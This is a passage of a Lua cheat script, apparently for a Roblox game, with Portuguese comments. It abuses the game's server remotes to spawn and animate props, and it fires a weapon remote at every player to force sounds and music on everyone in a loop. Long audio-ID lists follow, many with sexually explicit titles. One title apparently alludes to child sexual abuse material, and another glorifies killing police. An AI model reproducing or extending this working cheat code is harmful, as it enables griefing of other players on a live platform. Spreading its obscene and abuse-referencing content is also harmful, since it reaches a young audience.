    local SPAWN_RADIUS = 10
    local SPAWN_STEP = math.rad(30)  -- passo do ângulo
    local SPAWN_CONE = math.rad(70)  -- não spawna na frente do player
    local PI2 = math.pi * 2

    local PropsTab = Window:MakeTab({ "Props", "package" })

    -- ========================================================
    --  HELPERS
    -- ========================================================
    local function GetRoot()
        local char = LocalPlayer.Character
        local root = char and char:FindFirstChild("HumanoidRootPart")
        local hum = char and char:FindFirstChildOfClass("Humanoid")
        if root and hum and hum.Health > 0 then
            return root
        end
    end

    -- props que são seus (têm SetCurrentCFrame e o seu nome)
    local function GetMyProps()
        local list = {}
        local com = workspace:FindFirstChild("WorkspaceCom")
        if not com then
            return list
        end

        local myName = LocalPlayer.Name:lower()
        for _, folder in ipairs(com:GetChildren()) do
            for _, prop in ipairs(folder:GetChildren()) do
                if prop:FindFirstChild("SetCurrentCFrame") and prop.Name:lower():find(myName, 1, true) then
                    table.insert(list, prop)
                end
            end
        end
        return list
    end

    -- move um prop (alpha = suavização opcional)
    local function SetProp(prop, cf, alpha)
        pcall(function()
            if alpha then
                cf = prop:GetPivot():Lerp(cf, alpha)
            end
            prop.SetCurrentCFrame:InvokeServer(cf)
        end)
    end

    local function PickPropMaker()
        pcall(function()
            RE["1Too1l"]:InvokeServer("PickingTools", "PropMaker")
        end)
    end

    -- ========================================================
    --  AUTO RGB PROPS
    -- ========================================================
    PropsTab:AddSection({ "Props RGB" })

    local rgb = { Props = {}, Conns = {} }

    local function IsMyColorProp(obj)
        return obj:IsA("Model")
            and obj.Name:find(LocalPlayer.Name, 1, true) ~= nil
            and obj:FindFirstChild("ChangePropColor") ~= nil
    end

    local function StopRGB()
        for _, conn in ipairs(rgb.Conns) do
            conn:Disconnect()
        end
        rgb.Conns = {}
        rgb.Props = {}
    end

    local function StartRGB()
        StopRGB()

        local com = workspace:FindFirstChild("WorkspaceCom")
        if not com then
            return
        end

        for _, obj in ipairs(com:GetDescendants()) do
            if IsMyColorProp(obj) then
                table.insert(rgb.Props, obj)
            end
        end

        table.insert(rgb.Conns, com.DescendantAdded:Connect(function(obj)
            if IsMyColorProp(obj) and not table.find(rgb.Props, obj) then
                table.insert(rgb.Props, obj)
            end
        end))

        table.insert(rgb.Conns, RunService.Heartbeat:Connect(function()
            local color = Color3.fromHSV(tick() * 0.5 % 1, 1, 1)
            for i = #rgb.Props, 1, -1 do
                local prop = rgb.Props[i]
                if not prop or not prop.Parent then
                    table.remove(rgb.Props, i)
                else
                    pcall(function()
                        prop.ChangePropColor:InvokeServer(color)
                    end)
                end
            end
        end))
    end

    PropsTab:AddToggle({
        Name = "Auto RGB Props",
        Default = false,
        Callback = function(on)
            if on then
                StartRGB()
            else
                StopRGB()
            end
        end
    })

    -- ========================================================
    --  SPAWN PROP
    -- ========================================================
    PropsTab:AddSection({ "Spawn Prop" })

    local spawner = { On = false, Id = 0, Angle = 0 }

    local function SpawnOneProp()
        local root = GetRoot()
        if not root then
            return
        end

        local char = LocalPlayer.Character
        local tool = char:FindFirstChild("PropMaker") or LocalPlayer.Backpack:FindFirstChild("PropMaker")
        if not tool then
            PickPropMaker()
            tool = LocalPlayer.Backpack:FindFirstChild("PropMaker")
        end
        if not tool then
            return
        end
        tool.Parent = char

        -- escolhe um ângulo fora do cone da frente do player
        local look = root.CFrame.LookVector
        local facing = math.atan2(look.Z, look.X)
        local angle = spawner.Angle
        for _ = 1, 100 do
            local diff = math.abs((angle - facing + math.pi) % PI2 - math.pi)
            if diff >= SPAWN_CONE then
                break
            end
            angle = (angle + SPAWN_STEP) % PI2
        end
        spawner.Angle = (angle + SPAWN_STEP) % PI2

        local pos = root.Position + Vector3.new(math.cos(angle) * SPAWN_RADIUS, 0, math.sin(angle) * SPAWN_RADIUS)
        local model = workspace:FindFirstChild("Model")
        local sidewalk = model and model:FindFirstChild("Sidewalk")
        if not sidewalk then
            return
        end

        tool:WaitForChild("Tool_PropMake"):FireServer(sidewalk, pos)
    end

    PropsTab:AddToggle({
        Name = "Spawn Prop",
        Default = false,
        Callback = function(on)
            spawner.On = on
            spawner.Id += 1
            if not on then
                return
            end

            local id = spawner.Id
            task.spawn(function()
                PickPropMaker()
                task.wait(0.3)
                pcall(function()
                    RE["1Clea1rTool1s"]:FireServer("RequestingPropName", SPAWN_PROP[1], SPAWN_PROP[2])
                end)

                while spawner.On and spawner.Id == id do
                    pcall(SpawnOneProp)
                    task.wait(0.2)
                end
            end)
        end
    })

    -- ========================================================
    --  EFEITOS (cada um: toggle + sliders)
    --  Sliders: { "Nome", "Chave em Settings", min, max, incremento }
    -- ========================================================
    local Effects = {
        {
            Section = "Prop Cobra",
            Toggle = "Prop Cobra",
            Settings = { Speed = 10, Distance = 3.5, Side = 3.2 },
            Sliders = {
                { "Cobra Speed", "Speed", 1, 100 },
                { "Cobra Distance", "Distance", 1, 20 },
                { "Cobra Side", "Side", 0, 15 },
            },
            Step = function(s, dt, props, root)
                s.Time += dt * s.Speed
                local cf = root.CFrame
                local back = -cf.LookVector

                for i, prop in ipairs(props) do
                    local t = s.Time - i * 1.1
                    local side = math.sin(t) * s.Side
                    local height = math.cos(t * 0.8) * 1.4
                    local wiggle = math.sin(t * 0.4) * 0.6
                    local pos = root.Position
                        + back * (s.Distance * i)
                        + cf.RightVector * (side + wiggle)
                        + Vector3.new(0, height, 0)
                    SetProp(prop, CFrame.new(pos, pos + back), 0.35)
                end
            end
        },

        {
            Section = "Prop Orbit",
            Toggle = "Prop Orbit",
            Settings = { Speed = 5, Radius = 10, Height = 6 },
            Sliders = {
                { "Orbit Speed", "Speed", 1, 100 },
                { "Orbit Radius", "Radius", 2, 80 },
                { "Orbit Height", "Height", 0, 12 },
            },
            Step = function(s, dt, props, root)
                s.Time += dt * s.Speed
                local cf = root.CFrame

                for i, prop in ipairs(props) do
                    local a = s.Time + i * (PI2 / #props)
                    local pos = root.Position
                        + cf.RightVector * (math.cos(a) * s.Radius)
                        + cf.LookVector * (math.sin(a) * s.Radius)
                        + Vector3.new(0, s.Height - 6, 0)
                    SetProp(prop, CFrame.new(pos, root.Position))
                end
            end
        },

        {
            Section = "Prop Estrelas",
            Toggle = "Props Strela",
            Settings = { Speed = 1, Height = 30, Spacing = 12 },
            Sliders = {
                { "Velocidade", "Speed", 0.1, 5, 0.1 },
                { "Altura", "Height", 10, 80 },
                { "Espaçamento", "Spacing", 5, 40 },
            },
            Step = function(s, dt, props, root)
                s.Time += dt * s.Speed

                for i, prop in ipairs(props) do
                    local ang = i * 2.5
                    local radius = s.Spacing + i * 2
                    local offset = Vector3.new(
                        math.cos(ang) * radius + math.sin(s.Time * 1.5 + i * 3) * 4,
                        s.Height + math.sin(s.Time + i * 1.2) * 4,
                        math.sin(ang) * radius + math.cos(s.Time * 1.3 + i * 2) * 4
                    )
                    local spin = CFrame.Angles(
                        math.rad((s.Time * 40 + i * 50) % 360),
                        math.rad((s.Time * 35 + i * 30) % 360),
                        math.rad((s.Time * 25 + i * 60) % 360)
                    )
                    SetProp(prop, CFrame.new(root.Position + offset) * spin, 0.3)
                end
            end
        },

        {
            Section = "Prop Arms",
            Toggle = "Prop Arms",
            Settings = { Spacing = 3, Height = 1.5, Front = 4, Curve = 1 },
            Sliders = {
                { "Wing Spacing", "Spacing", 1, 15 },
                { "Wing Height", "Height", -3, 6 },
                { "Front Prop Distance", "Front", 2, 12 },
                { "Wing Curve", "Curve", 0, 6 },
            },
            Step = function(s, dt, props, root)
                local cf = root.CFrame
                local up = Vector3.new(0, s.Height, 0)
                local first = 1

                -- quantidade ímpar: o primeiro prop fica na frente
                if #props % 2 ~= 0 then
                    SetProp(props[1], CFrame.new(root.Position + cf.LookVector * s.Front + up))
                    first = 2
                end

                local count = 0
                for i = first, #props do
                    count += 1
                    local side = count % 2 ~= 0 and 1 or -1
                    local step = math.ceil(count / 2)
                    local pos = root.Position
                        + cf.RightVector * (side * (s.Spacing * step + 1.5))
                        - cf.LookVector * (step * s.Curve)
                        + up
                    SetProp(props[i], CFrame.new(pos))
                end
            end
        },

        {
            Section = "Prop Tornado",
            Toggle = "Prop Tornado",
            Settings = { Speed = 5, Size = 6, Height = 12 },
            Sliders = {
                { "Tornado Speed", "Speed", 1, 60 },
                { "Tornado Size", "Size", 2, 40 },
                { "Tornado Height", "Height", 5, 60 },
            },
            Step = function(s, dt, props, root)
                s.Time += dt * s.Speed
                local cf = root.CFrame

                for i, prop in ipairs(props) do
                    local f = i / #props
                    local a = s.Time + i * 0.6
                    local pos = root.Position
                        + cf.RightVector * (math.cos(a) * s.Size * f)
                        + cf.LookVector * (math.sin(a) * s.Size * f)
                        + Vector3.new(0, f * s.Height, 0)
                    local spin = CFrame.Angles(math.rad(s.Time * 40), math.rad(s.Time * 60), 0)
                    SetProp(prop, CFrame.new(pos) * spin, 0.35)
                end
            end
        },

        {
            Section = "Prop Portal",
            Toggle = "Prop Portal",
            Settings = { Speed = 1, Size = 6, Distance = 8, Height = 2 },
            Sliders = {
                { "Portal Speed", "Speed", 1, 100 },
                { "Portal Size", "Size", 1, 100 },
                { "Portal Distance", "Distance", 1, 100 },
                { "Portal Height", "Height", 1, 100 },
            },
            Step = function(s, dt, props, root)
                s.Time += dt * s.Speed * 0.8
                local cf = root.CFrame
                local center = root.Position + cf.LookVector * s.Distance + Vector3.new(0, s.Height, 0)

                for i, prop in ipairs(props) do
                    local a = (i - 1) / #props * PI2 + s.Time
                    local x = math.cos(a) * s.Size
                    local y = math.sin(a) * s.Size
                    local pos = center + cf.RightVector * x + Vector3.new(0, y, 0)
                    local spin = CFrame.Angles(math.rad(y * 5), math.rad(a * 180 / math.pi), 0)
                    SetProp(prop, CFrame.new(pos) * spin, 0.25)
                end
            end
        },

        {
            Section = "Prop Alinhado",
            Toggle = "Alinhado",
            Settings = { Forward = 2, Spacing = 3, Sway = 0.15, Speed = 1.5, Height = -2 },
            Sliders = {
                { "Espaço Linha", "Spacing", 1, 10 },
                { "Movimento Lateral Suave", "Sway", 0, 1, 0.05 },
            },
            Step = function(s, dt, props, root)
                s.Time += dt * s.Speed
                local cf = root.CFrame
                local look, right = cf.LookVector, cf.RightVector
                local base = root.Position + look * s.Forward + Vector3.new(0, s.Height, 0)

                for i, prop in ipairs(props) do
                    local amp = s.Sway * (0.8 + i / #props * 0.5)
                    local pos = base
                        + look * (s.Spacing * (i - 1))
                        + right * (math.sin(s.Time + i * 0.5) * amp)
                    SetProp(prop, CFrame.new(pos, pos + look), 0.35)
                end
            end
        },
    }

    -- ========================================================
    --  MOTOR DOS EFEITOS (uma conexão por efeito, para/inicia certo)
    -- ========================================================
    local function StopEffect(fx)
        if fx.Connection then
            fx.Connection:Disconnect()
            fx.Connection = nil
        end
    end

    local function StartEffect(fx)
        StopEffect(fx)
        fx.Settings.Time = 0

        fx.Connection = RunService.Heartbeat:Connect(function(dt)
            local root = GetRoot()
            if not root then
                return
            end

            local props = GetMyProps()
            if #props == 0 then
                return
            end

            fx.Step(fx.Settings, dt, props, root)
        end)
    end

    for _, fx in ipairs(Effects) do
        PropsTab:AddSection({ fx.Section })

        PropsTab:AddToggle({
            Name = fx.Toggle,
            Default = false,
            Callback = function(on)
                if on then
                    StartEffect(fx)
                else
                    StopEffect(fx)
                end
            end
        })

        for _, sl in ipairs(fx.Sliders) do
            PropsTab:AddSlider({
                Name = sl[1],
                Min = sl[3],
                Max = sl[4],
                Increase = sl[5] or 1,   -- redzlib usa Increase
                Increment = sl[5] or 1,  -- algumas versões usam Increment
                Default = fx.Settings[sl[2]],
                Callback = function(value)
                    fx.Settings[sl[2]] = value
                end
            })
        end
    end
end


local TabSound = Window:MakeTab({"Sound All", "volume-2"})


local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local Workspace = game:GetService("Workspace")

-- Função para tocar som globalmente via Remote
local function tocarGlobalmente(soundId)
    for _, player in ipairs(Players:GetPlayers()) do
        if player.Character and player.Character:FindFirstChild("HumanoidRootPart") then
            local hrp = player.Character.HumanoidRootPart
            local args = {
                [1] = hrp,
                [2] = hrp,
                [3] = Vector3.new(0, -1, 0),
                [4] = Vector3.new(0, 0, 0),
                [5] = hrp,
                [6] = hrp,
                [7] = tostring(soundId),
                [8] = tostring(soundId),
                [9] = { [1] = true },
                [10] = {
                    [1] = 25,
                    [2] = Vector3.new(0.25, 0.25, 100),
                    [3] = BrickColor.new(24),
                    [4] = 0.25,
                    [5] = Enum.Material.SmoothPlastic,
                    [6] = 0.25
                },
                [11] = true,
                [12] = false
            }

            local remote = ReplicatedStorage:FindFirstChild("RE")
            if remote and remote:FindFirstChild("1Gu1n") then
                pcall(function()
                    remote["1Gu1n"]:FireServer(unpack(args))
                end)
            end
        end
    end
end

-- Variáveis
local loopAtivo = false
local InputID = ""

-- TextBox para inserir o ID
TabSound:AddTextBox({
    Name = "Insira o ID Audio All",
    Description = "Digite o ID do som que deseja tocar globalmente",
    PlaceholderText = "Exemplo: 1234567890",
    ClearTextOnFocus = true,
    Callback = function(text)
        InputID = tonumber(text)
    end
})

-- Botão para tocar o som
TabSound:AddButton({
    Name = "Tocar Som Global",
    Description = "Toca o áudio para todos os jogadores",
    Callback = function()
        if InputID then
            tocarGlobalmente(InputID)

            local globalSound = Instance.new("Sound")
            globalSound.Parent = Workspace
            globalSound.SoundId = "rbxassetid://" .. InputID
            globalSound.Volume = 3
            globalSound.Looped = false
            globalSound:Play()

            task.delay(5, function()
                globalSound:Destroy()
            end)
        end
    end
})

-- Toggle de Loop Global
TabSound:AddToggle({
    Name = "Loop Global",
    Description = "Repetir som globalmente",
    Default = false,
    Callback = function(state)
        loopAtivo = state
        if loopAtivo then
            task.spawn(function()
                while loopAtivo do
                    if InputID then
                        tocarGlobalmente(InputID)

                        local globalSound = Instance.new("Sound")
                        globalSound.Parent = Workspace
                        globalSound.SoundId = "rbxassetid://" .. InputID
                        globalSound.Volume = 3
                        globalSound.Looped = false
                        globalSound:Play()

                        task.delay(5, function()
                            globalSound:Destroy()
                        end)
                    end
                    task.wait(3)
                end
            end)
        end
    end
})

TabSound:AddSection({ "memes-" })

local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local Workspace = game:GetService("Workspace")

-- Função para tocar som globalmente via Remote
local function tocarGlobalmente(soundId)
    for _, player in ipairs(Players:GetPlayers()) do
        if player.Character and player.Character:FindFirstChild("HumanoidRootPart") then
            local hrp = player.Character.HumanoidRootPart
            local args = {
                [1] = hrp,
                [2] = hrp,
                [3] = Vector3.new(0, -1, 0),
                [4] = Vector3.new(0, 0, 0),
                [5] = hrp,
                [6] = hrp,
                [7] = tostring(soundId),
                [8] = tostring(soundId),
                [9] = { [1] = true },
                [10] = {
                    [1] = 25,
                    [2] = Vector3.new(0.25, 0.25, 100),
                    [3] = BrickColor.new(24),
                    [4] = 0.25,
                    [5] = Enum.Material.SmoothPlastic,
                    [6] = 0.25
                },
                [11] = true,
                [12] = false
            }

            local remote = ReplicatedStorage:FindFirstChild("RE")
            if remote and remote:FindFirstChild("1Gu1n") then
                pcall(function()
                    remote["1Gu1n"]:FireServer(unpack(args))
                end)
            end
        end
    end
end

-- Lista completa de sons de memes
local sonsMemes = {
    {name = "Trollface laugh", id = "73753120048787"},
    {name = "troll face sussy", id = "9098738774"},
    {name = "troll cut", id = "8389041427"},
    {name = "troll transition", id = "7705506391"},
    {name = "troll laugh", id = "7816195044"},
    {name = "Magic2", id = "9066733515"},
    {name = "homero brasileo", id = "115224076671067"},
    {name = "LOUD Youve been trolled", id = "6787686247"},
    {name = "Fart Meme Sound", id = "6454805792"},
    {name = "Metal Rattle 2 SFX", id = "9116788555"},
    {name = "Hentai wiaaaaan", id = "88332347208779"},
    {name = "iamete cunasai", id = "108494476595033"},
    {name = "dodichan onnn...", id = "134640594695384"},
    {name = "Toma jack", id = "132603645477541"},
    {name = "Toma jackV2", id = "100446887985203"},
    {name = "Toma jack no sol quente", id = "97476487963273"},
    {name = "ifood", id = "133843750864059"},
    {name = "pelo geito ela ta querendo ram", id = "94395705857835"},
    {name = "lula vai todo mundo", id = "136804576009416"},
    {name = "coringa", id = "84663543883498"},
    {name = "shoope", id = "8747441609"},
    {name = "quenojo", id = "103440368630269"},
    {name = "sai dai lava prato", id = "101232400175829"},
    {name = "se e loko numconpeça", id = "78442476709262"},
    {name = "mita sequer que eu too uma", id = "94889439372168"},
    {name = "Hoje vou ser tua mulher e tu", id = "90844637105538"},
    {name = "Deita aqui eu mandei vc deitar sirens", id = "100291188941582"},
    {name = "miau", id = "131804436682424"},
    {name = "skibidi", id = "128771670035179"},
    {name = "BIRULEIBI", id = "121569761604968"},
    {name = "sai", id = "121169949217007"},
    {name = "risada boa dms", id = "127589011971759"},
    {name = "vacilo perna de pau", id = "106809680656199"},
    {name = "gomo gomo no!!!", id = "137067472449625"},
    {name = "arroto", id = "140203378050178"},
    {name = "iraaaa", id = "136752451575091"},
    {name = "não fica se achando muito não", id = "101588606280167"},
    {name = "WhatsApp notificação", id = "107004225739474"},
    {name = "Samsung", id = "123767635061073"},
    {name = "Shiiii", id = "120566727202986"},
    {name = "ai_tomaa miku", id = "139770074770361"},
    {name = "kuru_kuru", id = "122465710753374"},
    {name = "PM ROCAM", id = "96161547081609"},
    {name = "cavalo!!", id = "78871573440184"},
    {name = "deixa os garoto brinca", id = "80291355054807"},
    {name = "flamengo", id = "137774355552052"},
    {name = "sai do mei satnas", id = "127944706557246"},
    {name = "namoral agora e a hora", id = "120677947987369"},
    {name = "n pode me chutar pq seu celebro e burro", id = "82284055473737"},
    {name = "vc ta fudido vou te pegar", id = "120214772725166"},
    {name = "deley", id = "102906880476838"},
    {name = "Tu e um beta", id = "130233956349541"},
    {name = "Porfavor n tira eu nao", id = "85321374020324"},
    {name = "Olá beleza vc pode me dá muitos", id = "74235334504693"},
    {name = "Discord sus", id = "122662798976905"},
    {name = "rojao apito", id = "6549021381"},
    {name = "off", id = "1778829098"},
    {name = "Kazuma kazuma", id = "127954653962405"},
    {name = "sometourado", id = "123592956882621"},
    {name = "Estouradoespad", id = "136179020015211"},
    {name = "Alaku bommm", id = "110796593805268"},
    {name = "busss", id = "139841197791567"},
    {name = "Estourado wItb", id = "137478052262430"},
    {name = "sla", id = "116672405522828"},
    {name = "HA HA HA", id = "138236682866721"}
}

-- Preparar dropdown
local nomesSons = {}
local mapaSons = {}
for _, v in ipairs(sonsMemes) do
    table.insert(nomesSons, v.name)
    mapaSons[v.name] = v.id
end

local loopDropdownAtivo = false
local somSelecionado = nil

-- Cria dropdown
TabSound:AddDropdown({
    Name = "Memes Sons Globais",
    Description = "Escolha um som para tocar globalmente",
    Default = nomesSons[1],
    Options = nomesSons,
    Callback = function(valor)
        somSelecionado = mapaSons[valor]
    end
})

-- Botão de tocar som
TabSound:AddButton({
    Name = "Tocar Som Selecionado",
    Description = "Toca o som globalmente",
    Callback = function()
        if somSelecionado then
            tocarGlobalmente(somSelecionado)
            local s = Instance.new("Sound")
            s.SoundId = "rbxassetid://" .. somSelecionado
            s.Volume = 3
            s.Looped = false
            s.Parent = Workspace
            s:Play()
            task.delay(5, function() s:Destroy() end)
        end
    end
})

-- Toggle loop global
TabSound:AddToggle({
    Name = "Loop Som Global",
    Description = "Repete o som selecionado globalmente",
    Default = false,
    Callback = function(estado)
        loopDropdownAtivo = estado
        if loopDropdownAtivo then
            task.spawn(function()
                while loopDropdownAtivo do
                    if somSelecionado then
                        tocarGlobalmente(somSelecionado)
                        local s = Instance.new("Sound")
                        s.SoundId = "rbxassetid://" .. somSelecionado
                        s.Volume = 3
                        s.Looped = false
                        s.Parent = Workspace
                        s:Play()
                        task.delay(5, function() s:Destroy() end)
                    end
                    task.wait(1)
                end
            end)
        end
    end
})


local Tab = Window:MakeTab({"Music", "music"})

local function tocarMusica(id)
    local ReplicatedStorage = game:GetService("ReplicatedStorage")
    
    -- Rádio (ToolMusicText)
    local argsRadio = {
        [1] = "ToolMusicText",
        [2] = id
    }
    ReplicatedStorage:WaitForChild("RE"):WaitForChild("PlayerToolEvent"):FireServer(unpack(argsRadio))
    
    -- Casa (PickHouseMusicText)
    local argsCasa = {
        [1] = "PickHouseMusicText",
        [2] = id
    }
    ReplicatedStorage:WaitForChild("RE"):WaitForChild("1Player1sHous1e"):FireServer(unpack(argsCasa))

    -- Carro (PickingCarMusicText)
    local argsCarro = {
        [1] = "PickingCarMusicText",
        [2] = id
    }
    ReplicatedStorage:WaitForChild("RE"):WaitForChild("1Player1sCa1r"):FireServer(unpack(argsCarro))

    -- Scooter (PickingScooterMusicText)
    local argsScooter = {
        [1] = "PickingScooterMusicText",
        [2] = id
    }
    ReplicatedStorage:WaitForChild("RE"):WaitForChild("1NoMoto1rVehicle1s"):FireServer(unpack(argsScooter))
end

local function isValidMusicId(value)
    return value and value ~= "" and value ~= "Option 1" and not value:match("novas musica adds") and not value:match("musica brasil") and not value:match("musica do meu interece") and not value:match("musica dls por elas") and not value:match("meme abaixo") and not value:match("estourada")
end

Tab:AddTextBox({
    Name = "ID da música",
    PlaceholderText = "Digite o ID e pressione Enter",
    Callback = function(value)
        if value and value ~= "" then
            tocarMusica(tostring(value))
        end
    end
})

-- Dropdowns para Tab
local function createMusicDropdown(title, musicOptions, defaultOption)
    local musicNames = {}
    local categoryMap = {}
    for category, sounds in pairs(musicOptions) do
        for _, music in ipairs(sounds) do
            if music.name ~= "" then
                table.insert(musicNames, music.name)
                categoryMap[music.name] = {id = music.id, category = category}
            end
        end
    end

    local function playMusic(soundId)
        tocarMusica(tostring(soundId)) -- Usa a função tocarMusica para tocar em todos os contextos
    end

    Tab:AddDropdown({
        Name = title,
        Description = "all",
        Default = defaultOption,
        Multi = false,
        Options = musicNames,
        Callback = function(selectedSound)
            if selectedSound and categoryMap[selectedSound] then
                local soundId = categoryMap[selectedSound].id
                if soundId and soundId ~= "" and soundId ~= "4354908569" then
                    playMusic(soundId)
                end
            end
        end
    })
end

-- Dropdown "Forro"
createMusicDropdown("Forro", {
    ["forro"] = {
        {name = "forro mt bom", id = "106412079335663"},
        {name = "lembranças", id = "111551362636063"},
        {name = "Passinho do barão", id = "127786586963377"},
        {name = "Bloquinho Macumbeira", id = "138345050819224"},
        {name = "eu já tava bem", id = "93590122047380"},
        {name = "PISEIRO ESTOURADO (20 sgds de intro)", id = "133190351316780"},
        {name = "forro ja cansou", id = "74812784884330"},
        {name = "GRELO E O FE", id = "72200166265935"},
        {name = "lenbro ate hoje", id = "71531533552899"},
        {name = "escolha certa", id = "107088620814881"},
        {name = "forro da rezenha", id = "120973520531216"},
        {name = "forro dudu", id = "74404168179733"},
        {name = "forro sao joao", id = "106364874935196"},
        {name = "forro engraçado paia", id = "76524290482399"},
        {name = "100% forro vaquejada", id = "92295159623916"},
        
        {name = "PASTOR MIRIM E A LÍNGUA DOS ANJOS", id = "71153532555470"},
        {name = "PARA NÃO ESQUECER QUEM SOMOS", id = "88937498361674"},
        {name = "Uno zero", id = "112959083808887"},
        {name = "Iate do neymar", id = "135738534706063"},
        {name = "Batidao na aldeia", id = "79953696595578"},
        {name = "", id = ""},
        {name = "", id = ""}
    }
}, "Option 1")

-- Dropdown "Musicas e Memes Aleatorio"
createMusicDropdown("Musicas e Memes Aleatorio", {
    ["forro"] = {
        {name = "desca dai seu corno", id = "119738878921996"},
        {name = "GTA ESTOURADO", id = "109337680029292"},
        {name = "ANXIETY (Amapiano Re-fix)", id = "101483901475189"}, 
        {name = "Meu corpo, minhas regras", id = "127587901595282"},
        {name = "Megalovania but its only the melodies", id = "104500091160463"},
        {name = "androphono strikes back", id = "78312089943968"},
        {name = "Bamm Bamm", id = "128730685516895"},
        {name = "longe de mais", id = "124478512057763"},
        {name = "Garoto de Copacabana", id = "135648634110254"},
        {name = "CELL!", id = "117634275895085"},
        {name = "Boa vibe em Ubatuba", id = "139059061493558"},
        {name = "SLIP AWAY", id = "126152928520174"},
        {name = "Alone in Motion", id = "122379348696948"},
        {name = "Fade Away", id = "81002139735874"},
        {name = "Wounds & Wishes", id = "109347979566607"},
        {name = "Ascensão do Monarca", id = "101864243033211"},
        {name = "carro do ovo", id = "3148329638"},
        {name = "ingles bus (fling ou kill bus)", id = "123268013026823"},
        {name = "MIKU MIKU HATSUNE", id = "112783541496955"},
        {name = "Escalando a Seleção Brasileira para a Copa", id = "116546457407236"},
        {name = "", id = ""},
        {name = "", id = ""},
        {name = "", id = ""},
        {name = "", id = ""},
        {name = "", id = ""}
    }
}, "Option 1")

-- Dropdown "Funk"
createMusicDropdown("Funk", {
    ["Funk"] = {
        {name = "Meu Hd Chei De Cp", id = "118351471702293"},
        {name = "sla", id = "134763052215450"},
        {name = "tls", id = "126036553384258"},
        {name = "hoje eu acordei", id = "127870629973068"},
        {name = "aquela sister", id = "97708834121472"},
        {name = "set mc mn funk", id = "78631447496051"},
        {name = "tô com o piru desgovernado", id = "115837046053738"},
        {name = "eu tô doida pra te dar", id = "11505819302675"},
        {name = "eu não sou gay", id = "82816587043443"},
        {name = "i like trains", id = "94410505324605"},
        {name = "quem gosta de bucetão", id = "84434631780133"},
        {name = "vai mamar o bonde", id = "137888824649807"},
        {name = "sla", id = "92524227941055"},
        {name = "vem me fudendo", id = "136574160308808"},
        {name = "matar os policia e nossa meta", id = "72559750723073"},
        {name = "AURA!", id = "112984167725214"},
        {name = "Carnavel - mc mamãe", id = "96934467275534"},
        {name = "o sossego acabou", id = "125354466627612"},
        {name = "Uniao Flasco", id = "81628621752701"},
        {name = "ANALONG FUNK", id = "112214814544629"},
        {name = "LALALALA", id = "107314654399868"},
        {name = "BALINHA", id = "112406825739796"},
        {name = "Amor Hospitalar", id = "96259351729049"},
        {name = "Assobio Turbulento", id = "88975584625558"},
        {name = "Tentar", id = "131267110896054"},
        {name = "FUNK NARUTO", id = "89473100926016"},
        {name = "eu gosto de tu fy", id = "73937969824874"},
        {name = "MACET 2 FUNK", id = "97063553131882"},
        {name = "Não Trate a Natalia mal", id = "76860168288557"},
        {name = "ou ou ou", id = "126196231406971"},
        {name = "meca", id = "108226178439659"},
        {name = "antares", id = "122938948937941"},
        {name = "Piranha Piranha", id = "123238370098753"},
        {name = "Batida do Tal Do Tbt", id = "91007045451630"},
        {name = "comeno uma prkinha", id = "94214367115154"},
        {name = "soca na danada", id = "100337717591420"},
        {name = "desce talarica", id = "110363768678499"},
        {name = "RITMADA DE VILAO", id = "121405804171398"},
        {name = "Paredao morcegao", id = "138120757806690"},
        {name = "Jogo", id = "73198805524530"},
        {name = "BEM VINDO AO HELIPA", id = "94672348312515"},
        {name = "de sainha bem curtinha (40s intro)", id = "140655042547224"},
        {name = "Ajoelha", id = "127052251825619"},
        {name = "Eu não nasci pra trabalhar", id = "95197852052116"},
        {name = "BITCH!", id = "103288558732219"},
        {name = "arabe funk", id = "93451391025129"},
        {name = "PUXANDO CBL", id = "78631447496051"},
        {name = "REBOLA", id = "121046655523341"},
        {name = "JOGA NO PAI", id = "128011871344522"},
        {name = "RADINHO", id = "139693447546059"},
        {name = "ESTOURADAO KKKK", id = "86839065790068"},
        {name = "TIPO NINO", id = "140336018782383"},
        {name = "NINO PT2", id = "97708834121472"},
        {name = "EXCITADINHA? KKKK", id = "110176270788146"},
        {name = "BERIMBAU KK", id = "77712236704085"},
        {name = "NAT FUNK", id = "107416893652681"},
        {name = "MTG EXPLODE", id = "81384105684889"},
        {name = "envolvidão (15 sgds de intro)", id = "127775034804421"},
        {name = "RAIL GRIND ESTOURADOOO", id = "135958179501280"},
        {name = "CLYXAL X NYT", id = "100258273816054"},
        {name = "SENTA E RBL", id = "107513285979080"},
        {name = "chairy", id = "130071638363509"},
        {name = "Seu Pedreiro", id = "116272171755349"},
        {name = "fuga na viatura", id = "131891110268352"},
        {name = "funkphonk fumando verde", id = "112143944982807"},
        {name = "que que sharke", id = "129546408528391"},
        {name = "pre treino", id = "136869502216760"},
        {name = "CVRL", id = "124244582950595"},
        {name = "batida Brega Violino (Beat Brega Funk)", id = "99399643204701"},
        {name = "Dança do Canguru (Pke Gaz1nh)", id = "86876136192157"},
        {name = "MONTAGEM ARABIANA (Pke Gaz1nh)", id = "78076624091098"},
        {name = "Manda o papo (NGI)", id = "132642647937688"},
        {name = "Viver bem", id = "82805460494325"},
        {name = "Faixa estronda", id = "121187736532042"},
        {name = "Ritmo Pixelado", id = "93928823862203"},
        {name = "Viagem Sonora", id = "79349174602261"},
        {name = "Melodia Virtual", id = "139147474886402"},
        {name = "Melodia Serena", id = "97011217688307"},
        {name = "SENTA", id = "124085422276732"},
        {name = "crazy-lol", id = "106958630419629"},
        {name = "V7", id = "80348640826643"},
        {name = "UIUAH", id = "82894376737849"},
        {name = "meta ritmo", id = "110091098283354"},
        {name = "CAPPUCCINO ASSASSINO (SPEDUP)", id = "132733033157915"},
        {name = "haha (NGI)", id = "122114766584918"},
        {name = "impostor syndrome funk", id = "123244893615420"},
        {name = "Apologise in brazil funk", id = "92090093126859"},
        {name = "sleeping city funk", id = "73811397460869"},
        {name = "monocle funk", id = "104589848375873"},
        {name = "dark age funk", id = "116976635180369"},
        {name = "digital funk", id = "120449053339564"},
        {name = "montagem tentana", id = "86173461299180"},
        {name = "montagem bêbado", id = "76423768678097"},
        {name = "n sei Kkk", id = "107553113067574"},
        {name = "montagem dimension", id = "91321899732034"},
        {name = "montagem cozes abece", id = "102688248317930"},
        {name = "montagem mordida", id = "125558044365066"}
    }
}, "Option 1")

-- Dropdown "Phonk"
createMusicDropdown("Phonk", {
    ["phonk"] = {
        {name = "wyles", id = "85385155970460"},
        {name = "Vai Que E No Vapor!", id = "94845998956451"},
        {name = "phonk kawai", id = "91502410121438"},
        {name = "querendo da a bucet@", id = "72720721570850"},
        {name = "vem no pocpoc", id = "102333419023382"},
